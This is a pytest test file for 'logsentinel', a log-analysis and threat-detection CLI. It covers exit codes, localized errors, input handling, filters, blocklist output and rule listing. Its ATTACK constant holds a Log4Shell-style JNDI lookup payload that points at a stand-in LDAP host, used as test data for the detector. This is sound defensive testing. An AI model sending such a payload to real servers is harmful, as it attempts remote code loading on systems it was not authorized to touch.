"""命令行：退出码、三语输出、过滤选项、多文件/压缩/标准输入、规则列表、打包。"""
import gzip
import json
import os
import re
import subprocess
import sys
from pathlib import Path

import pytest

from helpers import line, run_cli
from logsentinel import __version__, i18n
from logsentinel.rules import BEHAVIOR_RULES, RULES
from logsentinel.samples import generate

ROOT = Path(__file__).resolve().parents[1]
ATTACK = "/?x=${jndi:ldap://e/a}"


def write(path, rows):
    path.write_text("\n".join(rows) + "\n", encoding="utf-8")
    return path


@pytest.fixture
def demo_log(tmp_path):
    return write(tmp_path / "demo.log", generate())


# ---------------------------------------------------------------- 基本行为与退出码

def test_demo_exits_2_and_flags_exactly_the_six_attackers():
    code, out, err = run_cli("demo", "--lang", "en")
    assert code == 2 and err == ""
    flagged = set(re.findall(r"^(\d+\.\d+\.\d+\.\d+)\s", out, re.M))
    assert flagged == {f"203.0.113.{n}" for n in (10, 20, 30, 40, 50, 60)}
    assert "962 requests | 66 unique IPs" in out and "0 unparsable" in out


def test_clean_log_exits_0(tmp_path):
    log = write(tmp_path / "ok.log", [line("/", ip=f"10.0.0.{i}") for i in range(1, 9)])
    code, out, err = run_cli("analyze", log, "--lang", "en")
    assert code == 0 and err == "" and "8 requests" in out


@pytest.mark.parametrize("lang,needle", [("zh", "找不到文件"), ("ja", "ファイルが見つかりません"), ("en", "file not found")])
def test_missing_file_is_a_localized_error_with_exit_3(tmp_path, lang, needle):
    code, out, err = run_cli("analyze", tmp_path / "nope.log", "--lang", lang)
    assert code == 3 and needle in err and "Traceback" not in err and out == ""


def test_one_missing_file_among_several_fails_before_any_analysis(tmp_path, demo_log):
    code, out, err = run_cli("analyze", demo_log, tmp_path / "nope.log", "--lang", "en")
    assert code == 3 and out == "" and "nope.log" in err


def test_directory_and_unreadable_file(tmp_path):
    code, _, err = run_cli("analyze", tmp_path, "--lang", "en")
    assert code == 3 and "is a directory" in err
    locked = write(tmp_path / "locked.log", [line("/")])
    locked.chmod(0)
    try:
        if os.access(locked, os.R_OK):
            pytest.skip("running as root: permission bits are not enforced")
        code, _, err = run_cli("analyze", locked, "--lang", "en")
        assert code == 3 and "permission denied" in err
    finally:
        locked.chmod(0o644)


def test_empty_file_is_clean_but_garbage_only_file_is_an_error(tmp_path):
    empty = tmp_path / "empty.log"
    empty.write_bytes(b"")
    code, out, err = run_cli("analyze", empty, "--lang", "en")
    assert code == 0 and "0 requests" in out and err == ""
    # 回归：全是无法解析的行时原实现静默返回 0，定时任务会把“格式不对”读成“没有威胁”
    garbage = write(tmp_path / "garbage.log", ["hello", "world", "<html>", "\x00\x01\x02"])
    code, out, err = run_cli("analyze", garbage, "--lang", "en")
    assert code == 3 and "not a single line could be parsed" in err and "4 unparsable" in out
    assert "garbage.log:1" in out


def test_unparsed_lines_are_reported_and_majority_garbage_warns(tmp_path):
    log = write(tmp_path / "mixed.log", [line("/"), "junk 1", "junk 2", "", line("/a"), "junk 3"])
    out_json = tmp_path / "o.json"
    code, out, err = run_cli("analyze", log, "--lang", "en", "--json", out_json)
    assert code == 0 and "Read 6 lines: 3 unparsable" in out and "mixed.log:2" in out
    assert "warning: 3 of 5 lines could not be parsed" in err
    assert json.loads(out_json.read_text())["summary"]["input"] == {
        "sources": 1, "lines": 6, "parsed": 2, "unparsed": 3, "oversized": 0, "blank": 1}


def test_unwritable_output_is_a_localized_error(tmp_path, demo_log):
    for lang, needle in (("zh", "所在目录不存在"), ("ja", "ディレクトリが存在しません"), ("en", "directory does not exist")):
        code, _, err = run_cli("analyze", demo_log, "--html", tmp_path / "no" / "dir" / "r.html", "--lang", lang, "-q")
        assert code == 3 and needle in err and "Traceback" not in err


def test_usage_errors_exit_64_not_2_and_are_localized(tmp_path, demo_log):
    cases = [(["analyze"], "zh", "缺少必需的参数"), (["analyze"], "ja", "必須"), (["analyze"], "en", "required"),
             (["analyze", demo_log, "--flood-threshold", "0"], "en", "expected a positive integer, got 0"),
             (["analyze", demo_log, "--flood-threshold", "abc"], "zh", "需要正整数"),
             (["analyze", demo_log, "--flood-window", "-1"], "ja", "正の数"),
             (["analyze", demo_log, "--flood-window", "nan"], "en", "positive number"),
             (["analyze", demo_log, "--since", "yesterday"], "en", "cannot parse time yesterday"),
             (["analyze", demo_log, "--allow-ip", "10.0.0.0/33"], "en", "not a valid IP address or CIDR"),
             (["analyze", demo_log, "--allow-ip", "example.com"], "ja", "有効な IP アドレス"),
             (["analyze", demo_log, "--min-severity", "urgent"], "zh", "无效的取值"),
             (["analyze", demo_log, "--bogus"], "en", "unrecognized arguments: --bogus"),
             (["frobnicate"], "ja", "無効な値"), ([], "zh", "缺少必需的参数")]
    for args, lang, needle in cases:
        code, out, err = run_cli(*args, "--lang", lang)
        assert code == 64, (args, code)
        assert needle in err and "Traceback" not in err and out == "", (args, err)
    assert "用法：" in run_cli("--lang", "zh")[2] and "使い方:" in run_cli("--lang", "ja")[2]


def test_since_after_until_is_rejected(demo_log):
    code, _, err = run_cli("analyze", demo_log, "--since", "2026-12-02", "--until", "2026-12-01", "--lang", "en")
    assert code == 3 and "--since must not be later than --until" in err


def test_version_and_help_in_three_languages():
    code, out, _ = run_cli("--version")
    assert code == 0 and out.strip() == f"logsentinel {__version__}"
    for lang, needle in (("zh", "显示本帮助并退出"), ("ja", "このヘルプを表示して終了"), ("en", "show this help message and exit")):
        for sub in ([], ["analyze"], ["demo"], ["watch"], ["rules"]):
            code, out, err = run_cli(*sub, "--help", "--lang", lang)
            assert code == 0 and needle in out and err == "", (lang, sub)
    assert "--blocklist-format" in run_cli("analyze", "-h", "--lang", "en")[1]


def test_language_from_environment(monkeypatch, tmp_path):
    log = write(tmp_path / "a.log", [line("/")])
    monkeypatch.setenv("LOGSENTINEL_LANG", "ja")
    assert "リクエスト 1 件" in run_cli("analyze", log)[1]
    assert "1 requests" in run_cli("analyze", log, "--lang", "en")[1]      # 命令行参数优先于环境变量
    monkeypatch.setenv("LOGSENTINEL_LANG", "en_US.UTF-8")
    assert "1 requests" in run_cli("analyze", log)[1]


# ---------------------------------------------------------------- 输入

def test_multiple_files_gzip_and_stdin_together(tmp_path):
    rows = generate()
    a = write(tmp_path / "a.log", rows[:300])
    with gzip.open(tmp_path / "b.log.gz", "wt", encoding="utf-8") as fh:
        fh.write("\n".join(rows[300:600]) + "\n")
    stdin = ("\n".join(rows[600:]) + "\n").encode()
    out_json = tmp_path / "o.json"
    code, out, err = run_cli("analyze", a, tmp_path / "b.log.gz", "-", "--lang", "en", "--json", out_json, stdin=stdin)
    assert code == 2 and err == "" and "962 requests | 66 unique IPs | 54 alerts" in out
    doc = json.loads(out_json.read_text())
    assert doc["summary"]["input"]["sources"] == 3 and doc["summary"]["input"]["lines"] == 962
    assert {a["source"] for a in doc["alerts"] if a["source"]} <= {str(a), str(tmp_path / "b.log.gz"), "<stdin>"}
    single = run_cli("demo", "--lang", "en", "--json", tmp_path / "d.json")
    assert json.loads((tmp_path / "d.json").read_text())["summary"]["top_offenders"] == doc["summary"]["top_offenders"]


def test_files_given_newest_first_do_not_create_false_alerts(tmp_path):
    rows = generate()
    old, new = write(tmp_path / "old.log", rows[:481]), write(tmp_path / "new.log", rows[481:])
    forward = run_cli("analyze", old, new, "--lang", "en", "--json", tmp_path / "f.json")
    backward = run_cli("analyze", new, old, "--lang", "en", "--json", tmp_path / "b.json")
    f, b = (json.loads((tmp_path / n).read_text())["summary"] for n in ("f.json", "b.json"))
    assert forward[0] == backward[0] == 2
    assert {o["ip"] for o in b["top_offenders"]} == {o["ip"] for o in f["top_offenders"]}
    assert b["alerts_by_category"].get("flood", 0) <= f["alerts_by_category"]["flood"]


def test_stdin_only_and_twice(tmp_path):
    code, out, _ = run_cli("analyze", "-", "--lang", "en", stdin=(line(ATTACK) + "\n").encode())
    assert code == 2 and "1 requests" in out
    code, _, err = run_cli("analyze", "-", "-", "--lang", "en", stdin=b"")
    assert code == 3 and "only be given once" in err


def test_gzipped_stdin_via_subprocess(tmp_path):
    blob = gzip.compress((line(ATTACK) + "\n").encode())
    proc = subprocess.run([sys.executable, "-m", "logsentinel", "analyze", "-", "--lang", "en"], input=blob,
                          capture_output=True, cwd=ROOT, timeout=60)
    assert proc.returncode == 2 and b"1 requests" in proc.stdout and proc.stderr == b""


def test_json_lines_log_file(tmp_path):
    rows = [json.dumps({"time_iso8601": "2026-12-01T09:00:00+00:00", "remote_addr": "2001:db8::bad",
                        "request": f"GET {ATTACK} HTTP/1.1", "status": 200, "body_bytes_sent": 5,
                        "http_user_agent": "x", "http_referer": "-"}),
            json.dumps({"ts": 1764579601, "request": {"client_ip": "198.51.100.1", "method": "GET", "uri": "/",
                                                       "headers": {"User-Agent": ["ok"]}}, "status": 200, "size": 1})]
    log = write(tmp_path / "access.json", rows)
    code, out, _ = run_cli("analyze", log, "--lang", "en", "--blocklist", tmp_path / "deny.conf")
    assert code == 2 and "2 requests | 2 unique IPs" in out
    assert (tmp_path / "deny.conf").read_text().startswith("deny 2001:db8::bad;")


# ---------------------------------------------------------------- 过滤与输出

def test_allow_ip_since_until_and_min_severity(tmp_path, demo_log):
    out_json = tmp_path / "o.json"
    code, out, _ = run_cli("analyze", demo_log, "--lang", "en", "--json", out_json,
                           "--allow-ip", "203.0.113.0/26", "--allow-ip", "2001:db8::/32")
    doc = json.loads(out_json.read_text())
    assert code == 0 and [o["ip"] for o in doc["summary"]["top_offenders"]] == []
    assert doc["summary"]["skipped_allowlisted"] == 362 and "362 allow-listed" in out

    code, out, _ = run_cli("analyze", demo_log, "--lang", "en", "--json", out_json,
                           "--since", "2026-12-01T09:12:00Z", "--until", "2026-12-01T18:19:59+09:00")
    doc = json.loads(out_json.read_text())
    offenders = [o["ip"] for o in doc["summary"]["top_offenders"]]
    assert code == 2 and "203.0.113.40" in offenders and "203.0.113.60" not in offenders   # 洪泛发生在 09:25
    assert doc["summary"]["skipped_out_of_range"] > 500
    assert "2026-12-01T09:12" in doc["summary"]["time_range"][0]

    code, out, _ = run_cli("analyze", demo_log, "--lang", "en", "--json", out_json, "--csv", tmp_path / "o.csv",
                           "--min-severity", "critical")
    doc = json.loads(out_json.read_text())
    assert code == 2 and len(doc["alerts"]) == 8 and doc["summary"]["alerts_total"] == 54
    assert "46 alerts below \"critical\"" in out
    assert len((tmp_path / "o.csv").read_text(encoding="utf-8-sig").splitlines()) == 9


def test_all_outputs_and_quiet(tmp_path, demo_log):
    paths = {k: tmp_path / f"out.{k}" for k in ("html", "json", "csv", "conf", "txt")}
    code, out, err = run_cli("analyze", demo_log, "-q", "--html", paths["html"], "--json", paths["json"],
                             "--csv", paths["csv"], "--blocklist", paths["conf"], "--lang", "ja")
    assert code == 2 and out == "" and err == ""
    assert "脅威分析レポート" in paths["html"].read_text(encoding="utf-8")
    assert paths["csv"].read_bytes().startswith(b"\xef\xbb\xbftime,severity,rule_id")
    assert "ログイン総当たり攻撃" in paths["csv"].read_text(encoding="utf-8-sig")
    assert paths["conf"].read_text().count("deny ") == 5
    run_cli("analyze", demo_log, "-q", "--blocklist", paths["txt"], "--blocklist-format", "plain",
            "--blocklist-level", "critical")
    assert paths["txt"].read_text().split() == ["203.0.113.30", "203.0.113.10"]


def test_threshold_options_change_detection(tmp_path):
    rows = [line("/api/login", method="POST", status=401, ts=f"01/Dec/2026:09:00:{i:02d} +0000") for i in range(5)]
    log = write(tmp_path / "b.log", rows)
    assert "brute force" not in run_cli("analyze", log, "--lang", "en")[1]
    assert "brute force=1" in run_cli("analyze", log, "--lang", "en", "--brute-threshold", "5")[1]
    assert "brute force" not in run_cli("analyze", log, "--lang", "en", "--brute-threshold", "5", "--brute-window", "2")[1]


def test_demo_save_log_round_trips(tmp_path):
    saved = tmp_path / "sample.log"
    first = run_cli("demo", "--save-log", saved, "--lang", "en")
    second = run_cli("analyze", saved, "--lang", "en")
    assert first[0] == second[0] == 2 and first[1].splitlines()[1:] == second[1].splitlines()[1:]


# ---------------------------------------------------------------- rules 子命令

def test_rules_subcommand_lists_everything_in_each_language(tmp_path):
    for lang, name in (("zh", "SQL 注入：UNION 查询"), ("ja", "SQLインジェクション：UNION クエリ"), ("en", "SQL injection: UNION query")):
        code, out, err = run_cli("rules", "--lang", lang)
        assert code == 0 and err == "" and name in out
        for rid in [r.id for r in RULES] + list(BEHAVIOR_RULES):
            assert re.search(rf"^{re.escape(rid)}\s", out, re.M), rid
    assert f"{len(RULES) + len(BEHAVIOR_RULES)} rules" in run_cli("rules", "--lang", "en")[1]
    cfg = tmp_path / "r.json"
    cfg.write_text(json.dumps({"disable": ["PROBE-002"], "rules": [{"id": "X-1", "name": "Mine", "pattern": "zzz"}]}))
    code, out, _ = run_cli("rules", "--rules-file", cfg, "--lang", "en")
    assert code == 0 and "X-1" in out and "Mine (custom)" in out and "Disabled: PROBE-002" in out
    assert not re.search(r"^PROBE-002\s", out, re.M)


# ---------------------------------------------------------------- i18n 完整性

def test_every_message_has_three_non_empty_translations_with_matching_placeholders():
    for key, values in i18n.MESSAGES.items():
        assert len(values) == 3 and all(isinstance(v, str) and v.strip() for v in values), key
        fields = [sorted(set(re.findall(r"\{(\w+)\}", v))) for v in values]
        assert fields[0] == fields[1] == fields[2], key
        if key.startswith("argparse."):
            specs = [sorted(re.findall(r"%(?:\(\w+\))?[srd]", v)) for v in values]
            assert set(specs[0]) <= set(specs[2]) and set(specs[1]) <= set(specs[2]), key
            assert values[2] == key[len("argparse."):], key


def test_every_translation_key_used_in_code_exists():
    used = set()
    for path in (ROOT / "logsentinel").glob("*.py"):
        text = path.read_text(encoding="utf-8")
        used |= set(re.findall(r'\bt\(\s*"([^"]+)"', text))
        if path.name != "i18n.py":
            used |= {k for k in re.findall(r'"([a-z]+\.[a-z_.]+)"', text) if k in i18n.MESSAGES}
        used |= {f"{p}.{v}" for p, v in re.findall(r'label\("(\w+)",\s*"(\w+)"\)', text)}
    assert len(used) > 80
    missing = sorted(k for k in used if k not in i18n.MESSAGES and not k.endswith("."))
    assert missing == []
    unused = sorted(k for k in i18n.MESSAGES if k not in used and not re.match(
        r"(argparse\.|sev\.|cat\.|kind\.|[A-Z]+-\d{3})", k))
    assert unused == [], unused


def test_no_chinese_leaks_into_other_languages():
    kana = re.compile(r"[\u3040-\u30ff]")
    for key, (zh, ja, en) in i18n.MESSAGES.items():
        assert not re.search(r"[\u3040-\u30ff\u4e00-\u9fff]", en), key
        assert not kana.search(zh), key


# ---------------------------------------------------------------- 打包与健壮性

def test_pyproject_exposes_console_script():
    tomllib = pytest.importorskip("tomllib")          # Python 3.11+
    meta = tomllib.loads((ROOT / "pyproject.toml").read_text(encoding="utf-8"))
    assert meta["project"]["scripts"]["logsentinel"] == "logsentinel.cli:main"
    assert meta["project"].get("dependencies", []) == []
    from logsentinel.cli import main
    assert callable(main)


def test_module_entry_point_and_ascii_terminal_do_not_crash(tmp_path):
    env = {**os.environ, "PYTHONIOENCODING": "ascii", "LOGSENTINEL_LANG": "zh"}
    proc = subprocess.run([sys.executable, "-m", "logsentinel", "demo"], capture_output=True, cwd=ROOT, env=env, timeout=60)
    assert proc.returncode == 2 and b"Traceback" not in proc.stderr and b"203.0.113.30" in proc.stdout


def test_closed_pipe_does_not_traceback():
    proc = subprocess.run(f'"{sys.executable}" -m logsentinel rules --lang en | head -n 1', shell=True,
                          capture_output=True, cwd=ROOT, timeout=60)
    assert b"Traceback" not in proc.stderr and b"BrokenPipe" not in proc.stderr


def test_readme_rules_example_is_valid_and_documents_every_flag(tmp_path):
    readme = (ROOT / "README.md").read_text(encoding="utf-8")
    example = re.search(r"```json\n(.*?)```", readme, re.S).group(1)
    cfg = tmp_path / "rules.json"
    cfg.write_text(example, encoding="utf-8")
    code, out, err = run_cli("rules", "--rules-file", cfg, "--lang", "zh")
    assert code == 0 and err == "" and "内部接口探测" in out and "已禁用：PROBE-002" in out
    flags = set()
    for sub in ("analyze", "demo", "watch", "rules"):
        flags |= set(re.findall(r"(--[a-z][a-z-]+)", run_cli(sub, "--help", "--lang", "en")[1]))
    assert len(flags) > 20
    assert sorted(f for f in flags - {"--help"} if f not in readme) == []
    assert "LOGSENTINEL_LANG" in readme and f"{len(RULES)} 条" in readme
    for rid in BEHAVIOR_RULES:
        assert rid in readme


def test_ctrl_c_during_analysis_exits_130(monkeypatch, demo_log):
    from logsentinel import cli

    def boom(self, entry):
        raise KeyboardInterrupt

    monkeypatch.setattr(cli.Engine, "feed", boom)
    code, out, err = run_cli("analyze", demo_log, "--lang", "en")
    assert code == 130 and "Interrupted." in err and "Traceback" not in err


def test_argparse_translation_hook_passes_through_non_strings():
    # 回归（开发中发现）：Python 3.11/3.12 的 argparse 会对 None 调用翻译函数，钩子直接崩溃
    assert i18n._argparse_gettext(None) is None
    assert i18n._argparse_gettext("no such message") == "no such message"
    i18n.set_lang("ja")
    assert i18n._argparse_gettext("usage: ") == "使い方: "
